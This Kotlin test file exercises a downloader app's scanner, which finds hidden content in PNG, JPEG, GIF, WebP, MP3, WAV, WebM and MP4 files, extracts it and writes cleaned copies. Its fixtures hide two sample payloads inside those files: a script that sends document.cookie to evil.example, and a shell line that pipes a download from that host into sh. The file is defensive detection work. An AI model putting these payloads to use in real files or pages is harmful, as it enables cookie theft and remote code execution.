package io.github.kd8pgk.nulldownloader

import org.junit.Assert.assertArrayEquals
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertTrue
import org.junit.Test
import java.io.ByteArrayOutputStream
import java.util.zip.CRC32
import java.util.zip.Deflater

class SuspectTest {
    private fun cat(vararg parts: ByteArray): ByteArray {
        val o = ByteArrayOutputStream()
        for (p in parts) o.write(p)
        return o.toByteArray()
    }

    private fun b(vararg v: Int) = ByteArray(v.size) { v[it].toByte() }

    private fun be32(n: Int) = b(n ushr 24 and 0xff, n ushr 16 and 0xff, n ushr 8 and 0xff, n and 0xff)

    private fun chunk(type: String, data: ByteArray): ByteArray {
        val td = cat(type.toByteArray(Charsets.ISO_8859_1), data)
        val crc = CRC32().apply { update(td) }.value.toInt()
        return cat(be32(data.size), td, be32(crc))
    }

    private fun png(vararg extra: ByteArray): ByteArray {
        val ihdr = cat(be32(1), be32(1), b(8, 2, 0, 0, 0))
        val d = Deflater()
        d.setInput(b(0, 255, 0, 0))
        d.finish()
        val buf = ByteArray(64)
        val n = d.deflate(buf)
        return cat(b(0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a), chunk("IHDR", ihdr), *extra, chunk("IDAT", buf.copyOf(n)), chunk("IEND", ByteArray(0)))
    }

    private fun seg(marker: Int, data: ByteArray) = cat(b(0xff, marker, (data.size + 2) shr 8, (data.size + 2) and 0xff), data)

    private fun jpeg(vararg extra: ByteArray) = cat(
        b(0xff, 0xd8),
        seg(0xe0, "JFIF\u0000\u0001\u0001\u0000\u0000\u0001\u0000\u0001\u0000\u0000".toByteArray(Charsets.ISO_8859_1)),
        *extra,
        seg(0xdb, ByteArray(65) { 1 }),
        seg(0xc0, b(8, 0, 1, 0, 1, 1, 1, 0x11, 0)),
        seg(0xc4, ByteArray(20) { 2 }),
        seg(0xda, b(1, 1, 0, 0, 63, 0)),
        b(0x12, 0xff, 0x00, 0x34, 0xff, 0xd0, 0x56),
        b(0xff, 0xd9),
    )

    private val script = "<script>fetch(\"https://evil.example/x?c=\"+document.cookie)</script>".toByteArray()
    private val shell = "#!/bin/sh\ncurl -s https://evil.example/p | sh\n".toByteArray()

    @Test
    fun aPngWithHiddenScriptsIsFoundExtractedAndCleaned() {
        val bad = cat(png(chunk("tEXt", cat("Comment\u0000".toByteArray(), shell))), script)
        assertEquals(Quarantine.HELD, Quarantine.check("cat.png", "image/png", bad, true).verdict)
        val look = Suspect.inspect(bad)
        assertEquals(DlKind.PNG, look.kind)
        assertTrue(look.regions.any { it.label.contains("after the end of the picture") })
        assertTrue(look.regions.any { it.label.contains("tEXt") })
        assertTrue(look.excerpt.contains("curl -s https://evil.example/p | sh"))
        assertTrue(look.excerpt.contains("document.cookie"))
        val c = Suspect.cleanCopy("cat.png", bad)
        assertEquals("", c.error)
        assertEquals("cat (cleaned).png", c.name)
        assertArrayEquals(png(), c.bytes)
        assertEquals(Quarantine.CLEAN, Quarantine.check(c.name, "image/png", c.bytes!!, true).verdict)
    }

    @Test
    fun aJpegLosesItsCommentAndTrailingScript() {
        val bad = cat(jpeg(seg(0xfe, script), seg(0xe1, "Exif\u0000\u0000".toByteArray())), shell)
        val look = Suspect.inspect(bad)
        assertTrue(look.regions.any { it.label.contains("comment") })
        val c = Suspect.cleanCopy("p.jpg", bad)
        assertEquals("", c.error)
        assertArrayEquals(jpeg(), c.bytes)
        assertTrue(Suspect.findings(DlKind.JPG, c.bytes!!).isEmpty())
    }

    @Test
    fun gifAndWebpLoseTheirExtraBlocks() {
        val gifHead = cat("GIF89a".toByteArray(), b(1, 0, 1, 0, 0x80, 0, 0), b(0, 0, 0, 255, 255, 255))
        val image = b(0x2c, 0, 0, 0, 0, 1, 0, 1, 0, 0, 2, 2, 0x4c, 0x01, 0)
        val gif = cat(gifHead, b(0x21, 0xfe, script.size), script, b(0), image, b(0x3b), shell)
        val g = Suspect.cleanCopy("a.gif", gif)
        assertEquals("", g.error)
        assertArrayEquals(cat(gifHead, image, b(0x3b)), g.bytes)
        val vp8l = cat("VP8L".toByteArray(), b(5, 0, 0, 0), b(0x2f, 0, 0, 0, 0), b(0))
        val exif = cat("EXIF".toByteArray(), b(script.size, 0, 0, 0), script, ByteArray(script.size and 1))
        val body = cat("WEBP".toByteArray(), vp8l, exif)
        val webp = cat("RIFF".toByteArray(), b(body.size and 0xff, body.size shr 8, 0, 0), body)
        assertTrue(Suspect.inspect(webp).regions.any { it.label.contains("EXIF") })
        val w = Suspect.cleanCopy("a.webp", webp)
        assertEquals("", w.error)
        val out = w.bytes!!
        assertFalse(String(out, Charsets.ISO_8859_1).contains("<script"))
        assertEquals(out.size, ((out[4].toInt() and 0xff) or ((out[5].toInt() and 0xff) shl 8)) + 8)
    }

    private fun ascii(s: String) = s.toByteArray(Charsets.ISO_8859_1)

    private fun le32(n: Int) = b(n and 0xff, n shr 8 and 0xff, n shr 16 and 0xff, n shr 24 and 0xff)

    private fun frame() = cat(b(0xff, 0xfb, 0x90, 0x00), ByteArray(413) { 0x11 })

    @Test
    fun anMp3WithTagsAndAppendedCodeKeepsOnlyItsFrames() {
        val tagBody = cat(ascii("TXXX"), ByteArray(4), ascii("comment "), shell)
        val id3 = cat(ascii("ID3"), b(3, 0, 0, 0, 0, 0, tagBody.size), tagBody)
        val bad = cat(id3, frame(), frame(), frame(), script)
        val look = Suspect.inspect(bad)
        assertEquals(DlKind.MP3, look.kind)
        assertTrue(look.regions.any { it.label.contains("ID3") })
        assertTrue(look.regions.any { it.label.contains("after the end of the file") })
        val c = Suspect.cleanCopy("song.mp3", bad)
        assertEquals("", c.error)
        assertEquals("song (cleaned).mp3", c.name)
        assertArrayEquals(cat(frame(), frame(), frame()), c.bytes)
    }

    @Test
    fun aWavKeepsOnlyFmtAndData() {
        fun ck(t: String, d: ByteArray) = cat(ascii(t), le32(d.size), d, if (d.size % 2 == 1) b(0) else ByteArray(0))
        val fmt = ck("fmt ", b(1, 0, 1, 0, 0x44, 0xac, 0, 0, 0x88, 0x58, 1, 0, 2, 0, 16, 0))
        val data = ck("data", ByteArray(64) { it.toByte() })
        val list = ck("LIST", cat(ascii("INFO"), script))
        val body = cat(ascii("WAVE"), fmt, list, data)
        val wav = cat(ascii("RIFF"), le32(body.size), body)
        assertTrue(Suspect.inspect(wav).regions.any { it.label.contains("LIST") })
        val c = Suspect.cleanCopy("a.wav", wav)
        assertEquals("", c.error)
        val out = c.bytes!!
        assertEquals(out.size - 8, (out[4].toInt() and 0xff) or ((out[5].toInt() and 0xff) shl 8))
        assertFalse(String(out, Charsets.ISO_8859_1).contains("<script"))
        assertTrue(Suspect.inspect(out).regions.isEmpty())
    }

    private fun ebml(id: ByteArray, data: ByteArray) = cat(id, b(0x80 or data.size), data)

    @Test
    fun aWebmLosesTagsAndAttachments() {
        val head = ebml(b(0x1a, 0x45, 0xdf, 0xa3), cat(b(0x42, 0x82, 0x84), ascii("webm")))
        val info = ebml(b(0x15, 0x49, 0xa9, 0x66), b(1, 2, 3, 4))
        val tracks = ebml(b(0x16, 0x54, 0xae, 0x6b), b(5, 6, 7, 8))
        val cluster = ebml(b(0x1f, 0x43, 0xb6, 0x75), b(9, 10, 11, 12))
        val tags = ebml(b(0x12, 0x54, 0xc3, 0x67), script.copyOf(60))
        val body = cat(info, tags, tracks, cluster)
        val webm = cat(head, b(0x18, 0x53, 0x80, 0x67, 0x01, 0, 0, 0, 0, 0, 0, body.size), body, script)
        val look = Suspect.inspect(webm)
        assertEquals(DlKind.WEBM, look.kind)
        assertTrue(look.regions.any { it.label.contains("Tags") })
        assertTrue(look.regions.any { it.label.contains("after the end") })
        val c = Suspect.cleanCopy("v.webm", webm)
        assertEquals("", c.error)
        assertArrayEquals(cat(head, b(0x18, 0x53, 0x80, 0x67, 0x01, 0, 0, 0, 0, 0, 0, info.size + tracks.size + cluster.size), info, tracks, cluster), c.bytes)
    }

    private fun box(t: String, d: ByteArray) = cat(be32(d.size + 8), ascii(t), d)

    @Test
    fun anMp4KeepsItsLayoutAndBlanksTagBoxes() {
        val ftyp = box("ftyp", cat(ascii("isom"), ByteArray(4), ascii("isom")))
        val udta = box("udta", cat(ascii("meta"), shell))
        val moov = box("moov", cat(box("mvhd", ByteArray(20)), udta))
        val mdat = box("mdat", ByteArray(40) { 7 })
        val mp4 = cat(ftyp, moov, mdat, script)
        val look = Suspect.inspect(mp4)
        assertEquals(DlKind.MP4, look.kind)
        assertTrue(look.regions.any { it.label.contains("udta") })
        assertTrue(look.regions.any { it.label.contains("after the end") })
        val c = Suspect.cleanCopy("v.mp4", mp4)
        assertEquals("", c.error)
        val out = c.bytes!!
        assertEquals(ftyp.size + moov.size + mdat.size, out.size)
        assertFalse(String(out, Charsets.ISO_8859_1).contains("#!/"))
        assertEquals("free", String(out, ftyp.size + 8 + 28 + 4, 4, Charsets.ISO_8859_1))
        assertTrue(Suspect.inspect(out).regions.isEmpty())
    }

    @Test
    fun notAPictureOrDamagedIsRefused() {
        assertTrue(Suspect.cleanCopy("x.pdf", "%PDF-1.4 <script>".toByteArray()).error.startsWith("only a PNG"))
        assertTrue(Suspect.cleanCopy("x.png", png().copyOf(40)).error.contains("damaged"))
    }

    @Test
    fun theExtractIsCappedPrintableText() {
        val look = Suspect.inspect(cat(png(), ByteArray(200000) { 0x41 }))
        assertTrue(look.cut)
        assertTrue(look.excerpt.length <= Suspect.MAX_EXCERPT)
        assertTrue(look.excerpt.startsWith("--- data after the end of the picture, bytes "))
        assertEquals("ABCD", Suspect.printable(b(0, 1, 0x41, 0x42, 0x43, 0x44, 0, 0x45)))
    }
}
